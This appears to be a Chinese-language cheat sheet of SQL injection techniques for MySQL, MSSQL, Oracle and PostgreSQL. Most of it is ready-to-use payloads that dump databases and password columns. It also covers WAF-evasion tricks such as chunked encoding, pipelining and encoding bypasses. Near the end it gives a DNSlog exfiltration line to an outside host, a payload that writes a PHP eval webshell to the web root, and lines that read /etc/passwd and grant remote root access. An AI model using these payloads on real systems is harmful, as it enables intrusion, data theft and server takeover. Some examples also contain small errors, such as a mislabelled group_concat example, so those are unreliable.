---
created: 2024-10-28T20:25
updated: 2026-12-05T23:26
---
# 前置知识

mysql、mssql、mariadb、oracle、postgresql

##### 注释符

1.单行注释符"#"

```sql
#这里是注释内容
```

2.单行注释符"--"

```sql
-- 这里是注释内容，注意符号"--"后面有个空格
```

在url编码中表现为"--+"，浏览器中空格符号会被处理掉，用+替代

3.多行注释符"/**/"

```sql
/*
这里是注释内容
这里是注释内容
这里是注释内容
*/
```

##### 字符串连接符

```
MSSQL：‘a’+‘b’=‘ab’
MYSQL：‘a’ ‘b’=‘ab’
Oracle：‘a’||‘b’=‘ab’
```

##### show

show 语句主要用于获取关于数据库、表、列、服务器状态、权限等元数据（metadata）或管理信息。它不用于查询表中的实际数据（这一点用于与 select 语句区分），而是提供数据库系统本身的结构和配置信息

```
show databases;			--列出所有可用的数据库
show tables;			--列出当前数据库中所有的表
```

##### concat

字符串函数，用于将多个字符串连接成一个单一的字符串

```
SELECT CONCAT('Hello', ' ', 'World');
-- 结果：'Hello World'
```

##### group_concat

聚合函数，用于将一个分组内的多行字符串值连接成一个单一的字符串

```
SELECT CONCAT(first_name, ' ', last_name) AS full_name FROM employees WHERE id = 1;
-- 结果: 'John Doe' (如果id为1的员工名字是John Doe)
```

##### group by

是一个 SQL 子句，用于将具有相同值的行分组到摘要行中，常与聚合函数（如 `COUNT()`, `SUM()`, `AVG()`, `MAX()`, `MIN()`）一起使用

##### rand

不带参数时，每次调用都会生成一个新的、介于 `0`（包含）和 `1`（不包含）之间的随机浮点数（0-1之间的随机数生成器），带一个整数参数 `seed` 时，它会初始化随机数生成器，只要 `seed` 值相同，每次调用 `RAND(seed)` **序列**都会生成相同的随机数序列

```
SELECT RAND();      -- 每次执行可能得到不同的随机数，例如 0.123456789
SELECT RAND(1);     -- 第一次执行得到一个值，例如 0.4053932782701447
SELECT RAND(1);     -- 第二次执行（在同一个会话中）得到相同的值 0.4053932782701447
SELECT RAND(2);     -- 得到另一个值，例如 0.6552093868222622
```

##### count

统计结果的记录数

##### load_file

该函数可以通过加载绝对路径查看目标文件

```
?no=-1 union/**/select 1,load_file("//etc//passwd"),3,4-- 
```

##### "%"通配符模糊查询

```
SELECT * from app_info where appName like '%网%';
-- 模糊匹配含有“网”字的数据
SELECT * from app_info where appName like '%网';
-- 模糊匹配以“网”字结尾的数据
```

##### ST_Geohash

Geohash 是一种将任意精度的经纬度坐标编码为文本字符串的系统。Geohash 值是仅包含从中选择的字符的字符串"0123456789bcdefghjkmnpqrstuvwxyz"。

```
ST_GeoHash(longitude, latitude, max_length)
ST_GeoHash(point, max_length)
```

##### GTID

 (MySQL >= 5.6.X - 显错<=200)
GTID是MySQL数据库每次提交事务后生成的一个**全局事务标识符**，GTID不仅在本服务器上是唯一的，其在复制拓扑中也是唯一的

# 信息收集

#### 查询数据库版本

```
select version();				--mysql,mariadb,postgresql
select @@version();				--mssql
select banner from v$version where banner like 'Oracl%e';  --oracle
```

#### 查询所有数据库名

```
/*mysql*/
show databases;

/*mysql,mariadb*/
select schema_name from information_schema.schemata;

/*mssql*/
select name from master.sys.databases;

/*postgresql*/
select dataname from pg_database;\

/*oracle*/
select username from all_users;
```

#### 其它信息

```
select @@character_set_database;		--显示字符集
show tables;							--显示当前库中所有表名
select @@hostname;						--显示计算机名
select @@version_compile_os;			--显示系统版本
select @@basedir;						--显示mysql路径
select @@datadir;						--显示所有数据库路径
select User,Password from mysql.user;	--显示root密码
GRANT ALL PRIVILEGES ON . TO 'root'@'%' IDENTIFIED BY '123456' WITH GRANT OPTION;							--开启外连
```

# MySQL

SQL注入指用户输入的参数可控且没有被过滤，攻击者输入的恶意代码被传到后端与SQL语句一起构造并在数据库中执行

## 手工注入

### 注入点判断

数字型

`http://xxx.com/?id=1&n=1'`返回错误
`http://xxx.com/?id=1&n=1 and 1=1`返回正确

`http://xxx.com/?id=1&n=1' and 1=2`返回错误

字符型

`http://xxx.com/?id=1&n=1'`返回错误
`http://xxx.com/?id=1&n=1' and 1=1 and '1'='1`返回正确
`http://xxx.com/?id=1&n=1' and 1=2 and '1'='1`返回错误

搜索型

`http://xxx.com/?id=1&n=1'`返回错误
`http://xxx.com/?id=1&n=x%' and 1=1 and '%'='`返回正确
`http://xxx.com/?id=1&n=x%' and 1=2 and '%'='`返回错误

### 字段数判断

数字型

`http://xxx.com/?id=1&n=1 order by 6`返回正确
`http://xxx.com/?id=1&n=1 order by 7`返回错误
字段数为：6

字符型

`http://xxx.com/?id=1&n=1' order by 6 #`返回正确
`http://xxx.com/?id=1&n=1' order by 7 #`返回错误
字段数为：6

搜索型

`http://xxx.com/?id=1&n=x%' order by 6 #`返回正确
`http://xxx.com/?id=1&n=x%' order by 7 #`返回错误
字段数为：6

### 查找回显字段

数字型

`http://xxx.com/?id=1&n=1 and 1=2 union select 1,2,3,4,5,6`

字符型

`http://xxx.com/?id=1&n=1' and 1=2 union select 1,2,3,4,5,6 #`

搜索型

`http://xxx.com/?id=1&n=x%' and 1=2 union select 1,2,3,4,5,6 #`

### 查库名

数字型

`http://xxx.com/?id=1&n=1 and 1=2 union select 1,2,database(),4,5,6`

字符型

`http://xxx.com/?id=1&n=1' and 1=2 union select 1,2,database(),4,5,6 #`

搜索型

`http://xxx.com/?id=1&n=x%' and 1=2 union select 1,2,database(),4,5,6 #`

### 查表名

数字型

`http://xxx.com/?id=1&n=1 and 1=2 union select 1,2,group_concat(table_name),4,5,6 from information_schema.tables where table_schema='数据库名'`

字符型

`http://xxx.com/?id=1&n=1' and 1=2 union select 1,2,group_concat(table_name),4,5,6 from information_schema.tables where table_schema='数据库名'#`

搜索型

`http://xxx.com/?id=1&n=x%' and 1=2 union select 1,2,group_concat(table_name),4,5,6 from information_schema.tables where table_schema='数据库名'#`

### 查列命

数字型

`http://xxx.com/?id=1&n=1 and 1=2 union select 1,2,group_concat(column_name),4,5,6 from information_schema.columns where table_name='表格名'`

字符型

`http://xxx.com/?id=1&n=1' and 1=2 union select 1,2,group_concat(column_name),4,5,6 from information_schema.columns where table_name='表格名'#`

搜索型

`http://xxx.com/?id=1&n=x%' and 1=2 union select 1,2,group_concat(column_name),4,5,6 from information_schema.columns where table_name='表格名'#`

### 查数据

数字型

`http://xxx.com/?id=1&n=1 and 1=2 union select 1,2,group_concat(列名-1,列名-2),4,5,6 from 表格名`

字符型

`http://xxx.com/?id=1&n=1' and 1=2 union select 1,2,group_concat(列名-1,列名-2),4,5,6 from 表格名#`

搜索型

`http://xxx.com/?id=1&n=x%' and 1=2 union select 1,2,group_concat(列名-1,列名-2),4,5,6 from 表格名#`

## 联合注入

> union
>
> 用于合并两个或多个 SELECT 语句的结果集，攻击者利用这个特性，先使原始查询不返回任何有效数据（例如 WHERE 1=2），然后通过 `UNION SELECT` 语句来注入一个全新的查询，使查询结果显示在应用程序上

```
1' union select 1,<user()、database()>,3#

-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--

-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_name=''--

-1' union select 1,2,group_concat(username ,id , password) from 'users'--
```

## 报错注入

#### extractvalue

当 `xpath_expr` **不符合规范或包含非法字符**时，`EXTRACTVALUE()` 会产生一个错误，并且这个错误信息会包含导致错误的字符串，总的来说是利用**无效的 `XPath` 表达式**来触发错误并回显信息

```
extractvalue(XML_target,XPath_string)

XML_target：目标xml文件名
xpath_expr: 一个 XPath 表达式，用于指定要提取的 XML 片段
```

```
1' and (extractvalue(1,concat(0x7e,database(),0x7e)))#

1' and (extractvalue(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e)))#

1' and (extractvalue(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users'),0x7e)))#

1' and (extractvalue(1,concat(0x7e,(select password from (select password from users where username='admin1') b),0x7e)))#
```

#### updatexml

与 `EXTRACTVALUE()` 类似，当 `xpath_expr` **不符合规范或包含非法字符**时，`UPDATEXML()` 也会产生错误，并且在报错信息中显示导致错误的那个无效字符串。

```
UPDATEXML(xml_target, xpath_expr, new_xml)

xml_target: 要修改的 XML 文档。
xpath_expr: 一个 XPath 表达式，用于定位要更新的节点。
new_xml: 用于替换或插入的新 XML 片段。
```

```
123' and (updatexml(1,concat(0x5c,database(),0x5c),1))#

1' and (updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e),1))#

1' and (updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users'),0x7e),1))#

1' and (updatexml(1,concat(0x7e,(select password from (select password from users where username='admin1') b),0x7e),1))#

1' and updatexml(1,(select concat(0x7e,password,0x7e) from users limit 1,1),1) --
```

#### floor

（8.x>mysql>5.0）

一个数学函数，用于返回小于或等于指定数字的**最大整数**（即向下取整）。它在几乎所有主流数据库系统（MySQL, SQL Server, PostgreSQL, Oracle 等）中都存在。

在 MySQL 中，`FLOOR()` 本身不是一个用于错误注入的函数。然而，当它与 `GROUP BY` 子句以及 `RAND()` 函数（非确定性函数）结合使用时，可以触发一个**重复键错误**（Duplicate entry for key '...'）。这种错误会暴露尝试插入到唯一索引中的重复值，从而泄露数据。

```
FLOOR(number)
```

```
1' union select count(*),floor(rand(0)*2) x from information_schema.schemata group by x#

1' union select count(*),concat(floor(rand(0)*2),database()) x from information_schema.schemata group by x#

1' union select count(*),concat(floor(rand(0)*2),0x3a,(select concat(table_name) from information_schema.tables where table_schema='dvwa' limit 0,1)) x from information_schema.schemata group by x#

1' union select count(*),concat(floor(rand(0)*2),0x3a,(select concat(column_name) from information_schema.columns where table_name='users' and table_schema='dvwa' limit 0,1)) x from information_schema.schemata group by x#

1' union select count(*),concat(floor(rand(0)*2),0x3a,(select concat(user,0x3a,password) from dvwa.users limit 0,1)) x from information_schema.schemata group by x#
```

#### EXP

`EXP()` 是一个数学函数，用于计算 e 的幂（e 是自然对数的底数，约等于 2.71828）。它在几乎所有主流数据库系统（MySQL, SQL Server, PostgreSQL, Oracle 等）中都存在。

`EXP()` 本身也不是直接用于错误注入的函数。然而，当它的参数**过大**时，会触发一个**数值溢出错误**（Numeric overflow error），因为 `e` 的非常大的指数会导致结果超出数据库可表示的浮点数范围。攻击者可以利用这一点，将他们想要获取的数据转换为一个大数字，或者与一个大数字结合，然后通过 `EXP()` 触发溢出，从而在错误信息中泄露数据。

```
EXP(number)
```

```
1 and exp(~(select * from(select user())a));
```

#### st_latfromgeohash

（mysql>=5.7.x）

从 geohash 字符串值返回纬度，作为 [−90, 90] 范围内的双精度数字。

```
ST_LatFromGeoHash(geohash_str)

geohash_str：ST_GeoHash函数的返回值
```

```
1' and ST_LatFromGeoHash(concat(0x7e,(select user()),0x7e))--
1' and ST_LatFromGeoHash(concat(0x7e,database(),0x7e))--

1' and ST_LatFromGeoHash(concat(0x7e,(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e))--

1' and ST_LatFromGeoHash(concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users'),0x7e))--

1' and ST_LatFromGeoHash(concat(0x7e,(select password from (select password from users where username='admin1') b),0x7e))--
```

#### st_longfromgeohash

（mysql>=5.7.x）

从 geohash 字符串值返回经度，作为 [−180, 180] 范围内的双精度数字

```
ST_LongFromGeoHash(geohash_str)

geohash_str：ST_GeoHash函数的返回值
```

```
1' and ST_LongFromGeoHash(concat(0x7e,database(),0x7e))--
```

#### st_pointfromgeohash

```
')or ST_PointFromGeoHash(version(),1)--

')or ST_PointFromGeoHash((select table_name from information_schema.tables where table_schema=database() limit 0,1),1)--

')or ST_PointFromGeoHash((select column_name from information_schema.columns where table_name = 'manage' limit 0,1),1)--

')or ST_PointFromGeoHash((concat(0x23,(select group_concat(user,':',`password`) from manage),0x23)),1)--
```

#### geometrycollection

```
1' and GeometryCollection((select * from (select * from
(select @@version)f)x))
```

#### linestring

```
1' and linestring(select database());#
```

#### polygon

```
1' and polygon((select*from (select name_const(version(),1))x))
```

#### multipoint

```
1' and multipoint(select database());#
```

#### multilinestring

#### multipolygon

#### GTID_SUBSET 和 GTID_SUBTRACT

(MySQL >= 5.6.X - 显错<=200)

GTID_SUBSET( set1 , set2) - 若在 set1 中的 GTID，也在 set2 中，返回 true (set1 是 set2 的子集)，否则返回 false

GTID_SUBTRACT( set1 , set2 ) - 返回在 set1 中，不在 set2 中的 GTID 集合 ( set1 与 set2 的差集)

GTID_SUBSET() 和 GTID_SUBTRACT() 函数，输入值都是 GTIDset ，当输入有误时，就会报错

```
GTID_SUBSET(subset_gtid_set, superset_gtid_set)

subset_gtid_set：GTID 集合字符串，我们想要检查它是否是子集
superset_gtid_set：GTID 集合字符串，我们想要检查它是否包含 subset_gtid_set
```

```
/*gtid_subset*/
') or gtid_subset(concat(0x7e,(SELECT GROUP_CONCAT(user,':',password) from manage),0x7e),1)--

/*gtid_subtract*/
') or gtid_subtract(concat(0x7e,(SELECT GROUP_CONCAT(user,':',password) from manage),0x7e),1)--

1%' and gtid_subset(concat(0x7e,(select databse()),0x7e),1) and '%'='
```

## 宽字节注入

GBK 是占2个字节（也就是名叫宽字节，只要字节大于1的都是）
ASCII 占1个字节
PHP中编码为GBK ，函数执行添加的是ASCII编码，mysql默认字符集是GBK等宽字节字符集

```
<?php
$db = init_db();
$db->query("set SET NAMES 'gbk'); //设置gbk字符集
$username = addslashes($_GET['username']); //input: fuckdada' and 1=1#
$db->query("select * from table where username = '$username'");
?>
```

尝试输入`fuckdada' and 1=1#`，结果如下

```
select * from table where username = 'fuckdada\' and 1=1#'
```

很显然没办法直接进行sql注入，因为`'`被函数addslashes转义了，无法入侵到控制流中去
尝试输入`fuckdada%df' and 1=1#`，结果如下

```
//fuckdada%df' and 1=1# ⇢ fuckdada\xDF' and 1=1# ⇢ fuckdada\xDF\' and 1=1#
//数据流成功入侵到控制流

select * from table where username = 'fuckdada運' and 1=1#'
```

原理：

1. 比如使用`%df’`:会被PHP当中的addslashes函数转义为`%df\’`
2. `\`即url里面的`%5c`, `’`对应的url编码是`%27`，那么也就是说，`%df’`会被转义`%df%5c%27`
3. 倘若网站的字符集是GBK，mysql使用的编码也是GBK的话，就会认为`%df%5c%27`是一个宽字节
4. `%df%5c`会结合(因为宽字节是占两个字节，两个字节被解析成一个字符)，也就是汉字`運`的GBK编码形式。后面就有一个`’`就不再被`\`转义。就造成了一个攻击效果

```
?Id=1%df

?id=-1%df' union select 1,2,3--

?id=-1%df' union select 1,2,database()--

?id=-1%df' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=0x7365637572697479--（也可以用database()，这里是0x加上security的十六进制编码）

?id=-1%df' union select 1,2,group_concat(column_name) from information_schema.columns where table_name=0x7573657273--

?id=-1%df' union select 1,2,group_concat(id,username,password) from users--
```

**使用其他宽字节**

1. 不仅仅只是使用%df’ 进行宽字节绕过也可以使用其他的宽字节，只有满足字符串编码的要求
2. 常见使用的宽字节就是%df,其实当我们输入第一个ascill大于128就可以，转换是将其转换成16进制，eg:129转换0x81,然后在前面加上%就是%81
3. GBK首字节对应0x81-0xfe(129-239),尾字节对应0x40-0xfe(64-126)(除了0x7f【128】)
4. 比如一些 %df’ %81’ %82’ %de’ 等等（只有满足上面的要求就可以）

## 堆叠注入

```
1';show databases;--
1';show tables;--
1';show columns from `table_name`;--

?id=1';create table test like users;--
?id=1';drop table test;--

1';
handler flaghere open;			//打开
handler flaghere read first;			//读取
handler flaghere close;			//关闭
```

##  时间盲注

#### if

if(expr, v1, v2)：如果表达式expr成立，则返回结果v1，否则返回结果v2

#### substr

substr(s,n,len)/substring(s,n,len)：获取从字符串 s 中的第 n 个位置开始长度为 len 的字符串

#### left

left(s,len)：从字符串 s 的**开头**提取指定长度为 len 的子字符串

#### sleep

sleep(duration)：在duration参数给定的秒数之后运行

#### ascii

ascii(character_expression)：获取字符串中**最左边字符**的十进制 ASCII 值

```
#返回包延迟10秒返回说明存在时间盲注
1' and sleep(10)--
#猜解当前数据库名称长度
1' and if(length(database())=12,sleep(5),1)--
#用ASCII码猜解当前数据库名称
1' and if(ascii(substr(database(),1,1))=107,sleep(5),1)--
1’ and if(ascii(substr(database(),1,1))>115,1,sleep(5))–+
#猜解用户名称
1’ and if((substr((select user()),1,1)=‘r’),sleep(5),1)–+
```

## 布尔盲注

#### ifnull

ifnull(expr1,0)：如果第一个参数的表达式为 NULL，则返回备用值第二个参数

```
1' and substr((select user()),1,1)='r' --
1' and IFNULL((substr((select user()),1,1)='r'),0) --
```

## 二次注入

用户向数据库里存入恶意的数据，在数据被插入到数据库之前，会对数据库进行转义处理，但用户输入的数据的内容肯定是一点摸样也不会变的存进数据库里，而一般都默认为数据库里的信息都是安全的，查询的时候不会进行处理，所以当用户的恶意数据被web程序调用的时候就有可能出发SQL注入

```
$sql = "UPDATE users SET PASSWORD='$pass' where username='$ username' and password='$ curr\_pass' ";
```

传入用户名`admin' #`，语句变成了

```
$sql = "UPDATE users SET PASSWORD='$pass' where username='admin' #' and password='$curr\_pass' ";

$sql = "UPDATE users SET PASSWORD=’$pass’ where username=’admin‘
```



# MSSQL/SQL Server

在sql注入测试中，与mysql不同的是，mssql通常利用报错注入，插入恶意sql语句，让查询报错并且在返回的错误信息中回显实际想要查询的内容，如(查版本)：

```
http://xxx.com/xxx.aspx?id=1

http://xxx.com/xxx.aspx?id=1 and @@version>0
http://xxx.com/xxx.aspx?id=1 and 0/@@version>0
```

原理：@@version是MSSQL的全局变量，如果我们在“?id=1”后面加上“and @@version>0”，那么SQL Server 会尝试将“@@version”字符串类型强制抓换成int类型与0比较大小，但是类型转换失败，所以就将数据库信息暴露出来

## 手工注入

### 查用户

`http://xxx.com/xxx.aspx?id=1 and convert(int,User_name())>0`

### 查库名

`http://xxx.com/xxx.aspx?id=1 and convert(int,db_name())>0`

### 查表名

一起查

`http://xxx.com/xxx.aspx?id=1 AND (SELECT CONVERT(int, (SELECT STUFF((SELECT ',' + name FROM sys.tables FOR XML PATH('')), 1, 1, '')))) > 0`

一个个查

`http://xxx.com/xxx.aspx?id=1 and (select top 1 name from 数据库名.sys.all_objects where type=‘U’ AND is_ms_shipped=0)>0`

`http://xxx.com/xxx.aspx?id=1 and (select top 1 name from 数据库名.sys.all_objects where type=‘U’ AND is_ms_shipped=0)>0 and name not in (‘表名-1’))>0`

`http://xxx.com/xxx.aspx?id=1 and (select top 1 name from 数据库名.sys.all_objects where type=‘U’ AND is_ms_shipped=0)>0 and name not in (‘表名-1’,'表名-2'))>0`

### 查列名

`http://xxx.com/xxx.aspx?id=1 and (select top 1 column_name from 数据库名.information_schema.columns where table_name='表名-1')>0`

`http://xxx.com/xxx.aspx?id=1 and (select top 1 column_name from 数据库名.information_schema.columns where table_name='表名-1' and cloumn_name not in ('列名-1'))>0`

`http://xxx.com/xxx.aspx?id=1 and (select top 1 column_name from 数据库名.information_schema.columns where table_name='表名-1' and cloumn_name not in ('列名-1','列名-2'))>0`

### 查数据

`http://xxx.com/xxx.aspx?id=1 and (select top 1 列名-1 from 表名-1)>0`

## 报错注入

#### convert

利用了数据类型转换的错误，当尝试将一个非数字字符串强制转换为数字类型时，SQL Server 会抛出一个详细的错误，并显示出原始的字符串，利用该特性将查询结果与一个非数字字符进行拼接，从而触发报错

```
1' and SELECT CONVERT(INT, @@version); --

1' and select convert(INT,user_name()); --
```



## 时间盲注

#### waitfor delay

基于变量的时间盲注

```
declare @t nvarchar(100) set @t=concat(char(48),char(58),char(48),char(58),char(54)) waitfor delay @t--
```

# Oracle

## 手工注入

### 查库名

select sys_context('userenv','service_name') from dual;

## 联合注入

```
?id=-1' union select user,null from dual--

?id=-1' union select version,null from v$instance--

?id=-1' union select table_name,null from (select * from (select rownum as limit,table_name from user_tables) where limit=3)--

?id=-1' union select column_name,null from (select * from (select rownum as limit,column_name from user_tab_columns where table_name ='USERS') where limit=2)--

?id=-1' union select username,passwd from users--

?id=-1' union select username,passwd from (select * from (select username,passwd,rownum as limit from users) where limit=3)--
```

## 报错注入

#### ctxsys.drithsx.sn

```
1' and 1=ctxsys.drithsx.sn(1,(select user from dual))--?id=1' and 1=ctxsys.drithsx.sn(1,(select banner from v$version where banner like 'Oracle%))--

1' and 1=ctxsys.drithsx.sn(1,(select table_name from (select rownum as limit,table_name from user_tables) where limit= 3))--

1' and 1=ctxsys.drithsx.sn(1,(select column_name from (select rownum as limit,column_name from user_tab_columns where table_name ='USERS') where limit=3))--

1' and 1=ctxsys.drithsx.sn(1,(select passwd from (select passwd,rownum as limit from users) where limit=1))--
```

## 时间盲注

```
1' and 1=(case when ascii(substr(user,1,1))> 128 then DBMS_PIPE.RECEIVE_MESSAGE('a',5) else 1 end)--

1' and 1=(case when ascii(substr(user,1,1))> 64 then DBMS_PIPE.RECEIVE_MESSAGE('a',5) else 1 end)--
```

## 布尔盲注

```
1' and 1=(select decode(user,'SYSTEM',1,0,0) from dual)--

1' and 1=(select decode(substr(user,1,1),'S',1,0,0) from dual)--

1' and ascii(substr(user,1,1))> 64--
```



# PostgreSQL

## 手工注入

### 查库名

current_database()

## 报错注入

#### cast

与mssql类似，同样利用类型转换错误进行报错注入

```
1' and SELECT CAST(version() AS BOOLEAN);--
1' and select cast(database() as boolean);--
```

# Bypass

## 常规绕过

### 	hex编码绕过

`http://xxx.com/xxx.aspx?id=1';declare @s varchar(5000) set @s=0x73656c65637420636f6e7665727428696e742c64625f6e616d65282929 exec(@s)--`

`http://xxx.com/xxx.aspx?id=1';dEcLaRe @s vArChAr(5000) sEt @s=0x73656c65637420636f6e7665727428696e742c404076657273696f6e29 eXeC(@s)--`

原理：
declare @s varchar(5000)：声明一个局部变量@s，类型为varchar(5000)
0x73656c65637420636f6e7665727428696e742c64625f6e616d65282929：select convert(int,db_name())的hex编码
exec(@s)：调用函数exec()执行@s中的内容

### 过滤空格

用`/**/`，`%09`，`%0a`，`%0d`，`/|–|/`，`/@–|/`，`/?–|/`，`/|%20–%20|/`都可替代空格

### 过滤"="

用`like`替代
`union select pass from users where username like admin;`

### 过滤关键字

比如过滤了`union`、`select`、`where`关键字
`union/**/select/**/pass/**/from/**/users/**/where/**/username/**/like/**/admin;`

在关键字内部使用内联注释来绕过：
`uni/**/on/**/sel/**/ect/**/pass/**/fr/**/om/**/users/**/whe/**/re/**/username/**/like/**/admin;`

### 大小写绕过

如果程序中设置了过滤关键字，但是过滤过程中并没有对关键字组成进行深入分析过滤，导致只对整体进行过滤

`http://xxx.com/xxx.aspx?id=1';declare @s varchar(5000) set @s=0x73656c65637420636f6e7665727428696e742c64625f6e616d65282929 exec(@s)--`
`http://xxx.com/xxx.aspx?id=1';dEcLaRe @s varchar(5000) sEt @s=0x73656c65637420636f6e7665727428696e742c64625f6e616d65282929 eXeC(@s)--`

### 双写绕过

如果在程序中设置出现关键字之后替换为空，那么SQl注入攻击也不会发生。对于这样的过滤策略可以使用双写绕过。因为在过滤过程中只进行了一次替换

如过滤了关键词`union`，通过双写`uniunionon`的写法来绕过

### URL编码绕过

### 内联注释绕过

使用`/**/`或`/!*某个版本的mysql 内容*/`来绕过，如
`uni/**/on sel/**/ect`
`/*!50000UNION SELECT*/`：这种语法在MySQL中称为版本特定的注释，50000表示只有当 MySQL 版本大于或等于 5.00.00 时，/*! 和 */ 之间的代码才会被执行。

### 过滤 and 和 or

mysql大小写不敏感，可用大小写绕过
十六进制编码或URL编码
符号和关键字替换`and`替换为`&&`，`or`替换为`||`
内联注入与多行注释`/!*内联注释内容*/`，`/*多行注释内容*/`
mysql会自动识别URL与Hex编码好的内容

### GET/POST转换绕过

waf 在对危险字符进行检测的时候，分别为 post 请求和 get 请求设定了不同的匹配规则，请求被拦截，变换请求方式有几率能绕过检测

### 脏数据溢出绕过

数据太多超过waf的检查范围，然后造成绕过，在注入的SQL语句签名填充垃圾数据（最好是POST传参，前提是目标支持）

### pipline绕过

http协议是由tcp 协议封装而来，当浏览器发起一个 http 请求时，浏览器先和服务器建立起连接tcp连接，然后发http 数据包，其请求头中包含了一个Connection字段，一般值为close，apache等容器根据这个字段决定是保持该tcp连接或断开
当发送的内容太大，超过一个http包容量，需要分多次发送时，值会变成keep-alive，即本次发起的http请求所建立的tcp连接不断开，直到所发送内容结束Connection为close为止
用burpsuite抓包提交复制整个包信息放在第一个包最后，有些waf会匹配第二个包的正属于正常参，不会对第一个包的参数进行检测，这样就可以绕过一些waf拦截

第一个数据包

```
Connection: keep-alive

username=%27+or+2-1%3D1+--+qwe&password=123&submit=%e7%99%bb%e5%bd%95
```

第二个数据包

```
Content-Length: 修改为提交数据的长度
Connection: close

username=admin&password=123&submit=%e7%99%bb%e5%bd%95
```

### 分块传输饶工

分块传输编码是`只在HTTP协议1.1版本`中提供的一种数据传送机制，对于压缩传输传输而言，可以一边压缩一边传输，将本该一次性传输的完整数据分块传输，从而绕过waf的检测

假设某个post请求体中的内容为

```
username=%27+or+2-1%3D1+--+qwe&password=123&submit=%e7%99%bb%e5%bd%95
```

使用分块传输，添加请求头`Transfer-Encodeing: Chunked`

```
8
username
22
=%27+or+2-1%3D1+--+qwe
1
&
8
password
4
=123
1
&
6
submit
19
=%e7%99%bb%e5%bd%95
0
```

最后的`0`代表结束传输

### 参数拆分绕过

### 白名单绕过

有些 WAF 会自带一些文件白名单，对于白名单 waf 不会拦截任何操作，比如白名单目录，白名单文件等等，所以可以利用这个特点，可以进行突破

`http://xxx.com/xxx.php/?id=1 and 1=2 union select 1,222222;-- `
`http://xxx.com/xxx.php/1.jpg?id=1 and 1=2 union select 1,222222;-- `

### 花括号绕过

花括号内左边是注释的内容

`http://xxx.com/xxx.php?id=1 and 1=2 union select {xxx 1},{xxx 2},{xxx 3};-- `

### 反引号绕过

```
http://xxx.com/xxx.php?id=1 and sleep(5)
```

```
http://xxx.com/xxx.php?id=1 and`sleep(5)`
```

### 等价函数绕过

if() -> case..when...then...else..end
`http://xxx.com/xxx.php/?id=1' or if((ascii(substr((select database()),1,1))>97),1,0)#`
`http://xxx.com/xxx.php/?id=1' or case when ascii(substr((select database()),1,1))>97 then 1 else 0 end#`

sleep() -> benchmark()
group_concat() -> concat_ws()
`selec group_concat(database());`
`selec concat_ws(1,database());`

substr() -> substring()、lpad()、rpad()、left()、mid()

## WAF规则层面绕过

### SQL注释符绕过

`union/**/select`
`union/aaaa%01bbs/select`
`union/aaaaaaaaaaaaaaaaaaaaaaaaaaaa/select`
内联注释：`/!xxxx/`

### 空白符号绕过

MySQL空白符：%90,%0A,%0B,%0D,%20,%0C,%A0,/xxx/
正则的空白符：%09,%0A,%0B,%0D,%20
Example-1：union%250Cselect
Example-1：union%25A0select

### 函数分割符号

concat%2520(
concat/**/(
concat%250c(
concat%25a0(

### 浮点数词法分析

select * from users where id=8E0union select 1,2,3,4,5,6,7,8,9,0
select * from users where id=8.0union select 1,2,3,4,5,6,7,8,9,0
select * from users where id=\Nunion select 1,2,3,4,5,6,7,8,9,0

## 无回显情况

### DNSlog外带注入

`http://xxx.com/xxx.php/?id=1' and 1=2 union select load_file(concat('\\\\',(select database()),'xxx.dnslog.cn\\a')); -- `

### 写入webshell

拿下数据库后如果有权限的话可以读取文件或者写入webshell

利用前提：
1.secure\_file\_priv为空
`show global variables like '%secure%'`

> secure\_file\_priv = 任意路径读写
> secure\_file\_priv = path 只能在该指定路径下读写
> secure\_file\_priv = null 不能读写

2.具有写入文件权限
3.知道网站绝对路径
`?no=-1 union/**/select 1,@@basedir,3,4-- `

##### into outfile

向网站写入一句话木马

```
?no=-1 union select '<?php @eval($\_POST\[CMD\]); ?>' into outfile '//var//www//html//shell.php'; -- 
```

